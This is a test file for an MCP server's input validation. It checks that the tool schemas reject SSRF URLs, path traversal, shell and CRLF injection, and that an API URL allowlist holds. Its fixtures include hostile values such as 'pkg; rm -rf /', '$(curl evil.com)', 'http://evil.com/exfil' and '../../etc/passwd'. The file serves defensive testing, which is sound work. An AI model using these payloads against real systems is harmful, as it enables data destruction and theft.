/**
 * SSRF validation tests for MCP server tool parameters.
 *
 * Per CVE-2026-26118 (Azure MCP Server SSRF, CVSS 8.8), all tool parameters
 * accepting URLs, file paths, or resource identifiers must be validated
 * against allowlists or constrained to safe character sets.
 */

import { describe, it, expect } from "vitest";
import { DiagnoseInputSchema } from "../../src/tools/diagnose.js";
import { GetFixInputSchema } from "../../src/tools/get-fix.js";
import { ExecuteFixInputSchema } from "../../src/tools/execute-fix.js";
import { ReportOutcomeInputSchema } from "../../src/tools/report-outcome.js";
import { SearchInputSchema } from "../../src/tools/search.js";
import { HealthInputSchema } from "../../src/tools/health.js";
import { loadConfig, validateApiUrl } from "../../src/config.js";

// ── Diagnose: ip_address SSRF prevention ─────────────────────────

describe("diagnose SSRF prevention", () => {
  const validSystemState = {
    os: { platform: "macos", version: "14.0", arch: "arm64" as const },
    hardware: { cpu: "M1", ram_gb: 16 },
    software: [],
    services: [],
    processes: [],
    errors: [],
    network: { connected: true, adapters: [] },
    disk: [],
    symptoms: ["slow"],
  };

  it("rejects ip_address containing URLs", () => {
    const input = {
      system_state: {
        ...validSystemState,
        network: {
          connected: true,
          adapters: [{
            name: "en0",
            type: "ethernet" as const,
            status: "connected" as const,
            ip_address: "http://evil.com/steal-token",
          }],
        },
      },
    };
    const result = DiagnoseInputSchema.safeParse(input);
    expect(result.success).toBe(false);
  });

  it("rejects dns_servers containing URLs", () => {
    const input = {
      system_state: {
        ...validSystemState,
        network: {
          connected: true,
          adapters: [],
          dns_servers: ["http://evil.com/exfil"],
        },
      },
    };
    const result = DiagnoseInputSchema.safeParse(input);
    expect(result.success).toBe(false);
  });

  it("accepts valid IPv4 address", () => {
    const input = {
      system_state: {
        ...validSystemState,
        network: {
          connected: true,
          adapters: [{
            name: "en0",
            type: "ethernet" as const,
            status: "connected" as const,
            ip_address: "192.168.1.1",
          }],
        },
      },
    };
    const result = DiagnoseInputSchema.safeParse(input);
    expect(result.success).toBe(true);
  });

  it("accepts valid IPv6 address", () => {
    const input = {
      system_state: {
        ...validSystemState,
        network: {
          connected: true,
          adapters: [{
            name: "en0",
            type: "wifi" as const,
            status: "connected" as const,
            ip_address: "fe80::1",
          }],
        },
      },
    };
    const result = DiagnoseInputSchema.safeParse(input);
    expect(result.success).toBe(true);
  });

  it("accepts valid DNS server IPs", () => {
    const input = {
      system_state: {
        ...validSystemState,
        network: {
          connected: true,
          adapters: [],
          dns_servers: ["8.8.8.8", "1.1.1.1"],
        },
      },
    };
    const result = DiagnoseInputSchema.safeParse(input);
    expect(result.success).toBe(true);
  });

  it("rejects ip_address with embedded newlines/CRLF injection", () => {
    const input = {
      system_state: {
        ...validSystemState,
        network: {
          connected: true,
          adapters: [{
            name: "en0",
            type: "ethernet" as const,
            status: "connected" as const,
            ip_address: "192.168.1.1\r\nHost: evil.com",
          }],
        },
      },
    };
    const result = DiagnoseInputSchema.safeParse(input);
    expect(result.success).toBe(false);
  });

  it("rejects oversized symptoms array", () => {
    const input = {
      system_state: {
        ...validSystemState,
        symptoms: Array(51).fill("symptom"),
      },
    };
    const result = DiagnoseInputSchema.safeParse(input);
    expect(result.success).toBe(false);
  });

  it("rejects oversized symptom string", () => {
    const input = {
      system_state: {
        ...validSystemState,
        symptoms: ["x".repeat(1001)],
      },
    };
    const result = DiagnoseInputSchema.safeParse(input);
    expect(result.success).toBe(false);
  });

  it("rejects oversized adapters array", () => {
    const input = {
      system_state: {
        ...validSystemState,
        network: {
          connected: true,
          adapters: Array(51).fill({
            name: "en0",
            type: "ethernet" as const,
            status: "connected" as const,
          }),
        },
      },
    };
    const result = DiagnoseInputSchema.safeParse(input);
    expect(result.success).toBe(false);
  });
});

// ── get-fix: path traversal prevention ───────────────────────────

describe("get-fix path traversal prevention", () => {
  it("rejects problem_id with path traversal and slashes", () => {
    for (const bad of ["../../etc/passwd", "../billing", "foo/../../outcomes", "a/b", ".", "..", "id; curl evil.com"]) {
      const result = GetFixInputSchema.safeParse({ problem_id: bad });
      expect(result.success, `expected '${bad}' to be rejected`).toBe(false);
    }

    for (const good of ["PROB-001", "com.microsoft.spooler_fix-1"]) {
      const result = GetFixInputSchema.safeParse({ problem_id: good });
      expect(result.success, `expected '${good}' to be accepted`).toBe(true);
    }
  });

  it("rejects system_profile.platform with special chars", () => {
    const result = GetFixInputSchema.safeParse({
      problem_id: "PROB-001",
      system_profile: { platform: "windows; curl evil.com" },
    });
    expect(result.success).toBe(false);
  });

  it("rejects platform longer than 50 chars", () => {
    const result = GetFixInputSchema.safeParse({
      problem_id: "PROB-001",
      system_profile: { platform: "a".repeat(51) },
    });
    expect(result.success).toBe(false);
  });
});

// ── execute-fix: package_id injection prevention ─────────────────

describe("execute-fix injection prevention", () => {
  it("rejects package_id with shell metacharacters", () => {
    const result = ExecuteFixInputSchema.safeParse({
      package_id: "pkg; rm -rf /",
      package_version: "1.0.0",
    });
    expect(result.success).toBe(false);
  });

  it("rejects package_version with URL", () => {
    const result = ExecuteFixInputSchema.safeParse({
      package_id: "com.microsoft.printer-fix",
      package_version: "http://evil.com",
    });
    expect(result.success).toBe(false);
  });

  it("accepts valid reverse-domain package ID", () => {
    const result = ExecuteFixInputSchema.safeParse({
      package_id: "com.microsoft/printer-fix",
      package_version: "1.2.3",
    });
    expect(result.success).toBe(true);
  });
});

// ── report-outcome: ID injection prevention ──────────────────────

describe("report-outcome injection prevention", () => {
  it("rejects fix_id with shell injection", () => {
    const result = ReportOutcomeInputSchema.safeParse({
      fix_id: "$(curl evil.com)",
      outcome: "success",
      health_delta: 5,
    });
    expect(result.success).toBe(false);
  });

  it("rejects execution_id with backticks", () => {
    const result = ReportOutcomeInputSchema.safeParse({
      fix_id: "FIX-001",
      execution_id: "`whoami`",
      outcome: "success",
      health_delta: 5,
    });
    expect(result.success).toBe(false);
  });
});

// ── search: query parameter injection ────────────────────────────

describe("search injection prevention", () => {
  it("rejects platform with URL characters", () => {
    const result = SearchInputSchema.safeParse({
      query: "printer fix",
      platform: "windows&callback=http://evil.com",
    });
    expect(result.success).toBe(false);
  });

  it("rejects query over 500 chars", () => {
    const result = SearchInputSchema.safeParse({
      query: "x".repeat(501),
    });
    expect(result.success).toBe(false);
  });

  it("accepts valid search query", () => {
    const result = SearchInputSchema.safeParse({
      query: "printer not printing on windows",
      platform: "windows",
      tier: "vendor",
    });
    expect(result.success).toBe(true);
  });
});

// ── health: metric name injection ────────────────────────────────

describe("health metric injection prevention", () => {
  it("rejects metric names with special chars", () => {
    const result = HealthInputSchema.safeParse({
      metrics: ["cpu; DROP TABLE metrics"],
    });
    expect(result.success).toBe(false);
  });

  it("rejects too many metrics", () => {
    const result = HealthInputSchema.safeParse({
      metrics: Array(51).fill("cpu_usage"),
    });
    expect(result.success).toBe(false);
  });

  it("accepts valid metric names", () => {
    const result = HealthInputSchema.safeParse({
      metrics: ["cpu.usage", "memory-free", "disk_io"],
    });
    expect(result.success).toBe(true);
  });
});

// ── Config: API URL allowlist ────────────────────────────────────

describe("config API URL allowlist (SSRF prevention)", () => {
  it.each([
    "https://evil.com/steal", "https://company.example", "http://api.justfixit.ai/api",
    "http://0.0.0.0:8080", "http://[::]:8080", "https://169.254.169.254",
    "not-a-url", "", "ftp://localhost:8080", "ws://127.0.0.1:8080",
    "https://user:password@api.justfixit.ai", "http://user:password@localhost:8080",
  ])("rejects an explicit invalid endpoint without selecting another origin: %s", (url) => {
    expect(() => validateApiUrl(url)).toThrow(/JUSTFIXIT_API_URL/);
  });

  it.each([
    "https://api.justfixit.ai", "https://api.staging.justfixit.ai", "https://api.dev.justfixit.ai",
    "http://localhost:8080", "http://127.0.0.1:8080", "http://[::1]:8080",
  ])("preserves the existing allowed endpoint %s", (url) => {
    expect(validateApiUrl(url)).toBe(url);
  });

  it("strips trailing slashes without changing endpoint identity", () => {
    expect(validateApiUrl("http://localhost:8080/base///")).toBe("http://localhost:8080/base");
  });

  it("fails closed when JUSTFIXIT_API_URL is omitted unless JUSTFIXIT_USE_HOSTED_API=true", () => {
    expect(() => loadConfig({})).toThrow(/Missing JUSTFIXIT_API_URL/);
    expect(loadConfig({ JUSTFIXIT_USE_HOSTED_API: "true" }).apiUrl).toBe("https://api.justfixit.ai");
  });

  it.each(["", "not-a-url", "https://company.example"])("fails startup for explicit invalid config %j", (apiUrl) => {
    expect(() => loadConfig({ JUSTFIXIT_API_URL: apiUrl, JUSTFIXIT_API_KEY: "operator-test-key" }))
      .toThrow(/JUSTFIXIT_API_URL/);
  });

  it("preserves an independently configured local endpoint and its key", () => {
    const config = loadConfig({ JUSTFIXIT_API_URL: "http://127.0.0.1:8080", JUSTFIXIT_API_KEY: "operator-test-key" });
    expect(config.apiUrl).toBe("http://127.0.0.1:8080");
    expect(config.apiKey).toBe("operator-test-key");
  });

  it.each(["not-a-url-with-private-value", "https://user:private-value@api.justfixit.ai"])(
    "does not expose supplied URL information in configuration errors", (url) => {
      let message = "";
      try { validateApiUrl(url); } catch (error) { message = (error as Error).message; }
      expect(message).toContain("JUSTFIXIT_API_URL");
      expect(message).not.toContain(url);
      expect(message).not.toContain("private-value");
    },
  );
});
